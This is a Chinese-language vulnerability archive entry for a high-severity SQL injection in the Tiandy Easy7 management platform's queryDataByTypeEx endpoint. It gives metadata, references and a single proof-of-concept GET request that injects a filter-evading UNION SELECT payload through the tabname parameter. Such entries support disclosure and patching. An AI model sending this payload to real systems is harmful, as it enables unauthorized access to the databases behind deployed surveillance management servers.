---
title: 天地伟业Easy7综合管理平台 queryDataByTypeEx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 天地伟业
product: Easy7综合管理平台
published: '2025-10-14'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1978009747542118400
biupoc_url: https://poc.biu.life/ti/DoAZ9VRbx5ktZisCpi6-qcWRJfsq3KdkWyB1dHrKfkgA-qADFp3fgukhUzfS9qmqjkXsOIR-poGJJaMI1Newpcbf1b-PoN8_sBuO8n1xMuCrM4897fkt9I5eon5o2aue
references:
- https://mrxn.net/jswz/easy7-workbook-queryDataByTypeEx-sqli.html
- https://www.gm7.org/archives/93921
- https://cn-sec.com/archives/5203763.html
- https://ddpoc.com/DVB-2025-10265.html
- https://cn-sec.com/archives/2200535.html
- https://zone.ci/e/tags/index.php?page=1&tagname=sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E&line=25&tempid=11
---

# 天地伟业Easy7综合管理平台 queryDataByTypeEx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DoAZ9VRbx5ktZisCpi6-qcWRJfsq3KdkWyB1dHrKfkgA-qADFp3fgukhUzfS9qmqjkXsOIR-poGJJaMI1Newpcbf1b-PoN8_sBuO8n1xMuCrM4897fkt9I5eon5o2aue) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：Easy7综合管理平台
- **收录日期**：2025-10-14
- **PoC 状态**：Public

## 描述

天地伟业Easy7综合管理平台 queryDataByTypeEx SQL注入漏洞

## PoC

```http
GET /Easy7/rest/workbook/queryDataByTypeEx?tabname=/*!TAB_WORKBOOK_TYPE*/where/**/1=1/**/union/**/select/**/md5(1),1 HTTP/1.1
```

独立文件：[`pocs/2025/2025_天地伟业easy7综合管理平台-querydatabytypeex-sql注入漏洞.http`](../../pocs/2025/2025_天地伟业easy7综合管理平台-querydatabytypeex-sql注入漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1978009747542118400
- https://mrxn.net/jswz/easy7-workbook-queryDataByTypeEx-sqli.html
- https://www.gm7.org/archives/93921
- https://cn-sec.com/archives/5203763.html
- https://ddpoc.com/DVB-2025-10265.html
- https://cn-sec.com/archives/2200535.html
- https://zone.ci/e/tags/index.php?page=1&tagname=sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E&line=25&tempid=11
